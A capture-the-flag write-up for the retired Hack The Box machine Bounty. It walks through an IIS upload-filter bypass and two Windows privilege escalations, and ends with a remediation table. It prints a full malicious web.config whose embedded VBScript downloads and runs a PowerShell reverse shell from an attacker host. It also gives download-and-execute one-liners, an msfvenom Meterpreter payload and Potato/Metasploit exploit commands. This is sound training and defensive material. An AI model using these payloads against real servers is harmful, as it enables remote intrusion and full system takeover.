# Hack The Box — Bounty

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows Server 2008 R2 Datacenter
**Target IP:** 10.10.10.93
**Skills:** IIS file-upload filter bypass via `web.config` RCE, Lonely Potato (`SeImpersonatePrivilege` → COM/NTLM-relay token theft), MS10-092 Task Scheduler privilege escalation
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Bounty hosts an IIS 7.5 site whose only real functionality is an image-upload form. The upload filter is strict about file content/extensions for the obvious candidates (`.asp`, `.aspx`), but doesn't account for `.config` files — a gap that leads straight to remote code execution, since IIS treats `web.config` as an executable configuration artifact rather than a passive upload. From there, `merlin`'s `SeImpersonatePrivilege` and a completely unpatched 2008 R2 install both independently lead to `SYSTEM`.

## Enumeration

### Nmap
Only one port is open:

| Port | Service |
|------|---------|
| 80 | Microsoft IIS httpd 7.5 |

### Web enumeration
The site shows only a static image of "Merlin the wizard" with nothing of interest in the page source. Directory brute-forcing turns up two paths that matter:
- `/transfer.aspx` — an upload form
- `/uploadedfiles` — where uploaded content is served back out

Testing the upload form shows it will only accept image file types — uploading `.asp`/`.aspx` directly is rejected outright.

## Initial Access

**Technique: IIS upload-filter bypass via `web.config`-based ASP execution**

The first avenue tried is the classic **null-byte extension bypass**: intercepting the upload in Burp and renaming the payload to something like `shell.aspx%00.jpg`, on the theory that the server's extension check reads up to the null byte and treats the file as a `.jpg`, while the underlying filesystem write still uses the full name and preserves the real `.aspx` extension. The upload itself succeeds this way, and the file lands in `/uploadedfiles`, but requesting it back returns an error rather than executing — the error message references `web.config`, which is IIS's own per-directory configuration file and a strong hint about where the real gap in the filter actually is.

Rather than blocking every non-image extension, the upload whitelist evidently permits `.config` through (likely because the developer's filter only ever considered the handful of script extensions commonly feared — `.asp`/`.aspx`/etc. — and didn't think to also restrict IIS's own configuration file format). That matters because `web.config` isn't just passive data to IIS: it's actively parsed by the web server, and IIS's **ASP handler can be registered from inside a `web.config` file itself**, meaning a `web.config` dropped into any directory under the site root effectively becomes a configuration-triggered code-execution primitive rather than needing a separate interpreted file extension at all — documented in detail in a well-known write-up on exactly this technique (Soroush Dalili, *"Upload a web.config File for Fun & Profit"*).

A `web.config` is crafted that (a) re-registers the ASP ISAPI handler for `*.config` paths, (b) removes `.config` and `web.config` from IIS's blocked/hidden segment lists (since both are blocked by default precisely to prevent this kind of abuse), and (c) embeds classic ASP/VBScript at the bottom of the same file:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
    <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<%@ Language=VBScript %>
<%
  call Server.CreateObject("WSCRIPT.SHELL").Run("cmd.exe /c powershell.exe -c iex(new-object net.webclient).downloadstring('http://10.10.14.54/Invoke-PowerShellTcp.ps1')")
%>
```

Uploading this through the same form (now with no filter to evade, since `.config` was never blocked) and then requesting `/uploadedfiles/web.config` causes IIS to parse it as both configuration *and* executable ASP in the same pass — the embedded VBScript runs server-side, invoking PowerShell to download and execute a Nishang `Invoke-PowerShellTcp.ps1` reverse shell:

```bash
nc -nlvp 443
```

This lands a shell as `merlin`.

A detail worth flagging operationally: uploaded files in `/uploadedfiles` are periodically purged by a cleanup job on the box, so the window to request the payload back before it's deleted is limited — this is why the reverse shell has to be triggered promptly after upload rather than left for later.

User flag: the flag is not visible with a normal directory listing — Windows marks `user.txt` as a **hidden file** in this case, so `Get-ChildItem` needs the `-Force` flag to surface it:
```powershell
gci -Force
```
User flag: `[REDACTED]`

## Privilege Escalation

Two independent privilege-escalation paths work on this box; both are shown here since the user's notes captured both.

### Path 1 — Lonely Potato (`SeImpersonatePrivilege` abuse)

**Technique: Local NTLM relay via a spoofed COM/OXID resolver, abusing `SeImpersonatePrivilege`**

`whoami /priv` shows `merlin` holds `SeImpersonatePrivilege` — a privilege that, on its face, is meant to let a service account impersonate a client that connects to it, but which is well known to be abusable for full privilege escalation to `SYSTEM` by any member of the "Potato" exploit family (Rotten/Juicy/Lonely/Rogue Potato). The mechanism: the exploit stands up a fake local OXID resolver and tricks a SYSTEM-level COM/RPC service (commonly the BITS service, triggered via a crafted `IStorage` COM moniker) into authenticating to it over NTLM on localhost. Because `SeImpersonatePrivilege` is held, the resulting SYSTEM authentication token can be captured and impersonated — turning "merely" having the right to impersonate authenticated callers into a full privilege escalation, since the exploit *makes* SYSTEM call back to itself.

```powershell
(new-object net.webclient).downloadfile('http://10.10.14.54/lonelypotato.exe', 'C:\users\merlin\appdata\local\temp\lp.exe')
(new-object net.webclient).downloadfile('http://10.10.14.54/rev.bat', 'C:\users\merlin\appdata\local\temp\rev.bat')
```
```bash
nc -nlvp 9001
```
```
C:\users\merlin\appdata\local\temp\lp.exe * C:\users\merlin\appdata\local\temp\rev.bat
```
This returns a shell running as `NT AUTHORITY\SYSTEM`.

### Path 2 — Unpatched kernel vulnerability (MS10-092 / Task Scheduler)

**Technique: Task Scheduler privilege escalation (MS10-092, part of the original Stuxnet exploit chain)**

`systeminfo` shows the box has **no hotfixes installed at all** — a strong signal to check for known local privilege-escalation exploits rather than assume the Potato route is the only path. Further enumeration with Sherlock confirms this directly:
```powershell
iex(new-object net.webclient).downloadstring('http://10.10.14.54/Sherlock.ps1')
Find-AllVulns
```
This flags the host as vulnerable to **MS10-092**, a flaw in the Windows Task Scheduler's XML task-definition handling where the CRC32 checksum used to validate a task's integrity could be forged, allowing a standard user to submit a task that Task Scheduler would run as `SYSTEM` without properly validating that it hadn't been tampered with — originally famous as one of the four zero-days chained together by Stuxnet.

A Meterpreter session is established first (via an `msfvenom`-generated PowerShell payload run through the existing Nishang shell) so Metasploit's local exploit tooling can be used directly:
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.54 LPORT=445 -f psh -o www/met-445.ps1
```
```
use exploit/multi/handler
```
```powershell
iex(new-object net.webclient).downloadstring('http://10.10.14.54/met-445.ps1')
```
With the Meterpreter session backgrounded, `post/multi/recon/local_exploit_suggester` corroborates the Sherlock finding and also surfaces **MS16-014** (a separate WMI-notification-handling flaw) as a usable alternative. Either of the following gets a SYSTEM shell:
```
use windows/local/ms10_092_schelevator
```
```
use windows/local/ms16_014_wmi_recv_notif
```

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| `web.config` upload RCE | Upload whitelist blocked script extensions but never restricted `.config`, and IIS allows `web.config` itself to register new executable handlers | Enforce a strict allow-list by content-type validation (not just extension), explicitly block `.config` uploads in any user-writable directory, and keep `web.config`/`.config` in IIS's hidden/blocked segment lists |
| `SeImpersonatePrivilege` granted to a low-privilege service account | Excessive privilege assignment lets any Potato-family exploit reach SYSTEM | Avoid granting `SeImpersonatePrivilege` to accounts that don't strictly need it; where unavoidable, patch against known COM/NTLM-relay-based Potato techniques and monitor for suspicious local RPC/COM activity |
| Fully unpatched OS (MS10-092 / MS16-014) | No hotfixes applied at all, leaving multiple public kernel/service privilege-escalation exploits viable | Maintain a regular patch cadence; prioritize advisories with known public exploit code |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- Burp Suite (request interception for the null-byte bypass attempt)
- Nishang (`Invoke-PowerShellTcp.ps1`)
- Sherlock (`Find-AllVulns`)
- Metasploit Framework (`multi/handler`, `local_exploit_suggester`, `ms10_092_schelevator`, `ms16_014_wmi_recv_notif`)
- msfvenom
- Lonely Potato
